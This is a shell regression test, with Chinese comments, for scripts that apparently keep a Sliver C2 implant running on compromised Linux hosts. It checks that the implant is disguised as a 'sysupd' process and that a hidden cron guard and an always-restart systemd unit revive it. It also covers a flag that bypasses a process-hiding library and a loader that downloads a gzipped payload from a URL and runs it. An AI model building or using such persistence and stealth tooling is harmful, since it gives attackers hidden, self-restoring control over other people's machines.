#!/bin/sh
# sliver_persist_test.sh — sliver_persist.sh v1.2 / sliver_uplink.sh v1.2 回归测试
# 必须在**一次性 Linux 容器/机器**里以 root 跑（会改 /etc/cron.d、/etc/systemd/system、/usr/local/lib、/run）
# 用法: sh tests/sliver_persist_test.sh <scripts_dir>
#   例: docker run --rm --network none -v $PWD/scripts:/opt/s:ro gcc:10-bullseye sh /opt/s/tests/sliver_persist_test.sh /opt/s
set -u
D="${1:-$(cd "$(dirname "$0")/.." && pwd)}"
S="$D/sliver_persist.sh"
U="$D/sliver_uplink.sh"
BIN=/tmp/.sysupd
NAME=sysupd
TOK=T1
FAIL=0
chk() { if [ "$2" = "$3" ]; then echo "PASS $1 ($2)"; else echo "FAIL $1 got=$2 want=$3"; FAIL=1; fi; }
cnt() {
    n=0
    for e in /proc/[0-9]*/exe; do
        t=$(readlink "$e" 2>/dev/null) || continue
        case "${t##*/}" in .sysupd|".sysupd (deleted)") n=$((n+1)) ;; esac
    done
    echo "$n"
}
killall_imp() {
    for e in /proc/[0-9]*/exe; do
        t=$(readlink "$e" 2>/dev/null) || continue
        case "${t##*/}" in .sysupd|".sysupd (deleted)")
            p=${e#/proc/}; p=${p%/exe}; kill -9 "$p" 2>/dev/null ;;
        esac
    done
    sleep 1
}

# 假植入体：改 comm 为 "(.sysupd)" 后 pause（还原真实植入体改写 comm 的行为）
cat > /tmp/fakeimp.c <<'CEOF'
#include <stdio.h>
#include <sys/prctl.h>
#include <unistd.h>
int main(){prctl(PR_SET_NAME, "(.sysupd)", 0,0,0); for(;;) pause(); return 0;}
CEOF
gcc -O2 -o /tmp/fakeimp /tmp/fakeimp.c || { echo "gcc failed"; exit 1; }
cp /tmp/fakeimp "$BIN" && chmod 700 "$BIN"

echo "######## T0 =="
chk "persist sh -n" "$(sh -n "$S" && echo ok)" ok
chk "uplink sh -n" "$(sh -n "$U" && echo ok)" ok
chk "initial cnt" "$(cnt)" 0

echo "######## T1 persist: cron/no-systemd 路径 =="
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "after install cnt" "$(cnt)" 1
chk "guard file exists" "$([ -x /usr/local/lib/.sysupd-guard.sh ] && echo yes)" yes
chk "cron file exists" "$([ -f /etc/cron.d/sysupd-guard-$TOK ] && echo yes)" yes
chk "cron line" "$(grep -c 'usr/local/lib/.sysupd-guard.sh' /etc/cron.d/sysupd-guard-$TOK)" 1
chk "guard has LDHIDE_BYPASS" "$(grep -c 'LDHIDE_BYPASS=1' /usr/local/lib/.sysupd-guard.sh)" 1
chk "guard has flock" "$(grep -c 'flock -n 9' /usr/local/lib/.sysupd-guard.sh)" 1
chk "guard syntax" "$(sh -n /usr/local/lib/.sysupd-guard.sh && echo ok)" ok

sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "re-install cnt" "$(cnt)" 1

echo "-- 遗留内联 cron 清扫"
cat > /etc/cron.d/sysupd-guard-keep <<'CEOF'
*/2 * * * * root pgrep -x .sysupd >/dev/null 2>&1 || (setsid /usr/local/lib/.sysupd >/dev/null 2>&1 &)
CEOF
printf '*/2 * * * * root /usr/local/lib/.sysupd-guard.sh >/dev/null 2>&1\n' > /etc/cron.d/sysupd-guard-OLDTOK
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "legacy keep cron gone" "$([ -f /etc/cron.d/sysupd-guard-keep ] && echo yes || echo no)" no
chk "legacy OLDTOK cron gone" "$([ -f /etc/cron.d/sysupd-guard-OLDTOK ] && echo yes || echo no)" no
chk "new cron kept" "$([ -f /etc/cron.d/sysupd-guard-$TOK ] && echo yes || echo no)" yes

echo "-- guard 收敛 3 -> 1"
"$BIN" & "$BIN" &
sleep 1
chk "before guard cnt" "$(cnt)" 3
sh /usr/local/lib/.sysupd-guard.sh; sleep 1
chk "after guard cnt" "$(cnt)" 1
sh /usr/local/lib/.sysupd-guard.sh; sh /usr/local/lib/.sysupd-guard.sh; sleep 1
chk "guard x2 cnt" "$(cnt)" 1

echo "-- guard 拉起 0 -> 1"
killall_imp
chk "killed cnt" "$(cnt)" 0
sh /usr/local/lib/.sysupd-guard.sh; sleep 1
chk "guard start cnt" "$(cnt)" 1

echo "-- 跨路径同一 agent"
cp "$BIN" /usr/local/lib/.sysupd
/usr/local/lib/.sysupd &
sleep 1
chk "two paths cnt" "$(cnt)" 2
sh /usr/local/lib/.sysupd-guard.sh; sleep 1
chk "guard cross-path cnt" "$(cnt)" 1

echo "-- 安装器跨路径判活"
killall_imp
/usr/local/lib/.sysupd &
sleep 1
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "installer sees other-path cnt" "$(cnt)" 1

echo "-- 安装器 flock 互斥"
( exec 8>/run/.sysupd-install.lock; flock -n 8; sleep 4 ) &
sleep 0.5
out=$(sh "$S" --bin "$BIN" --token "$TOK" --method cron 2>&1)
sleep 4.5
chk "flock busy log" "$(echo "$out" | grep -c 'busy')" 1

echo "-- dry-run"
rm -f /etc/cron.d/sysupd-guard-DRY1
out=$(sh "$S" --bin "$BIN" --token DRY1 --method cron --dry-run 2>&1)
chk "dry no cron" "$([ -f /etc/cron.d/sysupd-guard-DRY1 ] && echo yes || echo no)" no
chk "dry says dry" "$(echo "$out" | grep -c 'dry:' | awk '{print ($1>=1)?1:0}')" 1
chk "dry cnt unchanged" "$(cnt)" 1

echo "-- uninstall"
sh "$S" --bin "$BIN" --token "$TOK" --method uninstall || FAIL=1
sleep 1
chk "uninstall cnt" "$(cnt)" 0
chk "uninstall guard gone" "$([ -f /usr/local/lib/.sysupd-guard.sh ] && echo yes || echo no)" no
chk "uninstall cron gone" "$(ls /etc/cron.d/ 2>/dev/null | grep -c sysupd)" 0
chk "uninstall unit gone" "$([ -f /etc/systemd/system/sys-sysupd.service ] && echo yes || echo no)" no

echo "######## T2 persist: 伪 systemd 路径（stub systemctl）"
mkdir -p /run/systemd/system /usr/local/bin
cat > /usr/local/bin/systemctl <<'CEOF'
#!/bin/sh
echo "systemctl $*" >> /tmp/systemctl.log
case "$1" in
  restart)
    u="/etc/systemd/system/$2"
    b=$(grep -m1 '^ExecStart=' "$u" 2>/dev/null | cut -d= -f2)
    [ -n "$b" ] && { setsid nohup "$b" >>/tmp/imp.out 2>&1 </dev/null & }
    ;;
esac
exit 0
CEOF
chmod 755 /usr/local/bin/systemctl
"$BIN" & "$BIN" &
sleep 1
chk "T2 pre cnt" "$(cnt)" 2
sh "$S" --bin "$BIN" --token "$TOK" --method all || FAIL=1
sleep 1
chk "T2 unit file" "$(grep -c '^ExecStart=/tmp/.sysupd' /etc/systemd/system/sys-sysupd.service)" 1
chk "T2 Restart=always" "$(grep -c '^Restart=always' /etc/systemd/system/sys-sysupd.service)" 1
chk "T2 cnt converged" "$(cnt)" 1
chk "T2 no cron written" "$(ls /etc/cron.d/ 2>/dev/null | grep -c sysupd)" 0
chk "T2 guard not written" "$([ -f /usr/local/lib/.sysupd-guard.sh ] && echo yes || echo no)" no
sh "$S" --bin "$BIN" --token "$TOK" --method all || FAIL=1
sleep 1
chk "T2 re-install cnt" "$(cnt)" 1
chk "T2 systemctl restart called" "$(grep -c 'restart sys-sysupd.service' /tmp/systemctl.log)" 2
sh "$S" --bin "$BIN" --token "$TOK" --method uninstall >/dev/null 2>&1
sleep 1
chk "T2 final cnt" "$(cnt)" 0
rm -f /usr/local/bin/systemctl
rmdir /run/systemd/system 2>/dev/null

echo "######## U sliver_uplink"
if command -v python3 >/dev/null 2>&1 && command -v curl >/dev/null 2>&1; then
    mkdir -p /srv
    cp /tmp/fakeimp /srv/raw
    head -c 1100000 /dev/zero >> /srv/raw
    gzip -c /srv/raw > /srv/payload.gz
    ( cd /srv && python3 -m http.server 8001 --bind 127.0.0.1 >/dev/null 2>&1 & )
    sleep 1
    chk "uplink LDHIDE_BYPASS" "$(grep -c 'LDHIDE_BYPASS=1' "$U")" 1
    rm -f "$BIN" /usr/local/lib/.sysupd
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" --dry-run 2>&1)
    chk "U dry-run" "$(echo "$out" | grep -c 'dry-run')" 1
    chk "U dry no bin" "$([ -f "$BIN" ] && echo yes || echo no)" no
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 1
    chk "U uplink ok" "$(echo "$out" | grep -c 'sliver-up-ok')" 1
    chk "U cnt 1" "$(cnt)" 1
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    chk "U already-running" "$(echo "$out" | grep -c 'already-running')" 1
    sleep 1
    chk "U cnt still 1" "$(cnt)" 1
    cp /tmp/fakeimp /usr/local/lib/.sysupd
    "$BIN" & /usr/local/lib/.sysupd &
    sleep 1
    chk "U pre cnt" "$(cnt)" 3
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 1
    chk "U reap -> 1" "$(cnt)" 1
    ( exec 7>/run/.sysupd-uplink.lock; flock -n 7; sleep 3 ) &
    sleep 0.5
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 3
    chk "U busy" "$(echo "$out" | grep -c 'busy')" 1
    chk "U cnt unchanged" "$(cnt)" 1
    killall_imp
    chk "U final cnt" "$(cnt)" 0
else
    echo "SKIP uplink (no python3/curl)"
fi

[ "$FAIL" = 0 ] && echo "ALL PASS" || echo "SOME FAILED"
exit $FAIL
